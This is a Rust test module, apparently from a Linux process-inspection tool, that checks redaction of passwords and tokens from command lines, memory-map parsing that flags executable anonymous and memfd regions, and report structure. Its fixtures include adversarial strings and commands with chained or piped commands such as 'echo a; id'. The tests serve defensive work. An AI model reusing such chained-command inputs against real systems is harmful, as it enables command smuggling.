        }
        for args in [&["mysql", "-e", "select 1; select 2", "-u", "root", "-p"][..], &["tar", "-C", "/var/lib/mysql", "-pxf", "a b.tar"], &["grep", "password:", "/etc/a"], &["app", "--password", "--port", "80"], &["ssh", "-p", "2222", "h", "echo a; id"]] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v), v);
        }
    }

    /// Whoever writes a log line or starts a program chooses what is in it: the time goes with its length, and
    /// nothing nests.
    #[test]
    fn a_hostile_line_costs_no_more_than_its_length() {
        // this thread's own time: the machine may have other things to do
        let spent = || {
            // SAFETY: a zeroed timespec for the answer.
            unsafe {
                let mut t: libc::timespec = std::mem::zeroed();
                libc::clock_gettime(libc::CLOCK_THREAD_CPUTIME_ID, &mut t);
                t.tv_sec
            }
        };
        let began = spent();
        for p in ["\"", "\\\"", "'\"\\'\\\"", "a=a=", "password=x,", "x:x,", "a:b@", "(", "echo x|", "echo ", "password=\"x", "password=\\'", "\"password\":", "mysql -p", "password = ;", "by ", "\\", "ü'"] {
            let s = p.repeat((32 << 10) / p.len());
            line_without_secrets(&s);
            without_secrets(&[s]);
        }
        assert!(spent() - began < 10, "{} s", spent() - began);
    }

    /// A password ends where its argument ends, not at the first space or comma in it; only in a command
    /// for a shell does the rest say what ran. curl's long names for its logins count too.
    #[test]
    fn a_password_is_left_out_whole() {
        for (args, shown) in [
            (&["gpg", "--passphrase", "correct horse battery staple", "-c", "x"][..], "gpg --passphrase (left out) -c x"),
            (&["borg", "--password=two words, one &comma", "list"], "borg --password=(left out) list"),
            (&["env", "RESTIC_PASSWORD=two words", "restic", "backup"], "env RESTIC_PASSWORD=(left out) restic backup"),
            (&["docker", "run", "--env=DB_PASSWORD=two words", "db"], "docker run --env=DB_PASSWORD=(left out) db"),
            (&["bash", "-lc", "RESTIC_PASSWORD=x restic backup /etc"], "bash -lc RESTIC_PASSWORD=(left out) restic backup /etc"),
            (&["curl", "--user", "bob:two words", "--proxy-user", "al:x", "--user-agent", "me", "https://h"], "curl --user bob:(left out) --proxy-user al:(left out) --user-agent me https://h"),
            (&["curl", "-U", "al:x", "-u", "bob:y", "https://h"], "curl -U al:(left out) -u bob:(left out) https://h"),
            (&["mysql", "-ptwo words", "-e", "select 1; select 2", "app"], "mysql -p(left out) -e select 1; select 2 app"),
            (&["mysql", "-e", "a b; c", "-ptwo; words", "app"], "mysql -e a b; c -p(left out) app"),
            (&["app", "--password", "'two\u{fffd}words", "x"], "app --password (left out) x"),
            (&["curl", "-H", "X-Api-Key: two words", "-H", "Authorization: Digest a=b, c=d", "https://h"], "curl -H X-Api-Key: (left out) -H Authorization: (left out) https://h"),
            (&["redis-server", "--requirepass", "two words", "--masterauth", "a;b"], "redis-server --requirepass (left out) --masterauth (left out)"),
            (&["smbclient", "//nas/x", "-Ubob%two words"], "smbclient //nas/x -Ubob%(left out)"),
            (&["mysql", "-pa:b@c", "app"], "mysql -p(left out) app"),
            (&["sh", "-c", "echo x | sudo -S id"], "sh -c echo (left out) | sudo -S id"),
        ] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v).join(" "), shown);
        }
        // the report's other mentions of a process know its arguments too, not only the line they make
        let args = ["gpg", "-c", "sleep 30; :", "--passphrase", "correct horse battery staple"];
        use std::os::unix::process::CommandExt;
        let mut c = std::process::Command::new("/bin/sh").arg0(args[0]).args(&args[1..]).spawn().unwrap();
        std::thread::sleep(std::time::Duration::from_millis(200));
        let line = crate::sys::proc::command_line(c.id());
        let told = [shown_command(c.id() as i32, &line), shown_command(i32::MAX, "app --token abc")];
        let _ = c.kill();
        let _ = c.wait();
        assert_eq!(told, ["gpg -c sleep 30; : --passphrase (left out)", "app --token (left out)"], "{line}");
    }

    /// Paths with spaces, deleted files, and anonymous executable regions.
    #[test]
    fn memory_map() {
        let t = "\
55d0c000-55d0e000 r--p 00000000 08:01 131  /usr/bin/cat
55d0e000-55d12000 r-xp 00002000 08:01 131  /usr/bin/cat
7f00-7f01 rwxp 00000000 00:00 0
7f01-7f02 r-xp 00000000 00:05 9    /memfd:x (deleted)
7f02-7f03 r--p 00000000 08:01 77   /opt/my app/lib.so
7ffd-7ffe rw-p 00000000 00:00 0    [stack]
";
        let (files, n) = maps(t);
        assert_eq!(n, MapCounts { anon_exec: 1, write_exec: 1 });
        assert_eq!(files["/usr/bin/cat"].regions, 2);
        assert_eq!(files["/usr/bin/cat"].perms.iter().cloned().collect::<Vec<_>>(), vec!["r--p", "r-xp"]);
        assert!(files.contains_key("/memfd:x (deleted)") && files.contains_key("/opt/my app/lib.so") && files.contains_key("[stack]"));
    }

    /// Children depth first, each under its parent.
    #[test]
    fn tree_order() {
        let p = |pid, ppid| Sample { pid, ppid, comm: format!("p{pid}"), cmd: String::new(), uid: 0, state: 'S', threads: 1, rss: 0, ticks: 0, start: 0, kernel: false, io: None, fds: None };
        let all = [p(1, 0), p(10, 1), p(11, 10), p(12, 1), p(13, 11)];
        let mut by_parent: HashMap<i32, Vec<&Sample>> = HashMap::new();
        for x in &all {
            by_parent.entry(x.ppid).or_default().push(x);
        }
        let d: Vec<(usize, i32)> = descendants(1, &by_parent, 100).into_iter().map(|(d, s)| (d, s.pid)).collect();
        assert_eq!(d, vec![(1, 10), (2, 11), (3, 13), (1, 12)]);
        assert_eq!(descendants(1, &by_parent, 2).len(), 2);
        assert_eq!(file_part(7, "kworker/0:1"), "process-7-kworker01");
    }

    /// This test's own process: every section is there, and nothing breaks a code block.
    #[test]
    fn own_process() {
        let d = crate::distro::detect();
        let pid = std::process::id() as i32;
        let md = build(&d, pid, None).expect("own process");
        for h in ["## The process", "## Signs", "## The executable", "## Started by", "## Network", "## Privileges and isolation", "## Open files", "## Memory map", "## Environment", "## Raw /proc files"] {
            assert!(md.contains(h), "missing {h}");
        }
        assert!(md.contains("SHA-256") && !md.contains("SHA-256 | can't read"));
        assert_eq!(md.matches("```").count() % 2, 0, "every code block closed");
        assert!(build(&d, pid, Some(u64::MAX)).is_err(), "a different start time is another process");
        assert!(build(&d, i32::MAX, None).is_err());
    }

    /// An environment area a program wrote its title over: leftovers aren't variables, and are
    /// counted rather than listed; rpm -V flags in words.
    #[test]
    fn overwritten_environment() {
        let raw = b"hd -D [listener] 0 of 10-100 startups\0\x002\0LANG=C.UTF-8\0";
        let (env, bad) = environment(raw);
        assert_eq!(bad, 2);
        assert_eq!(env, vec![("LANG".to_string(), Some("C.UTF-8".to_string()))]);
        assert_eq!(rpm_flags("S.5....T."), vec!["size", "digest", "modification time"]);
        assert_eq!(kib("11804 kB"), crate::util::fmt_bytes(11804 * 1024));
    }
}
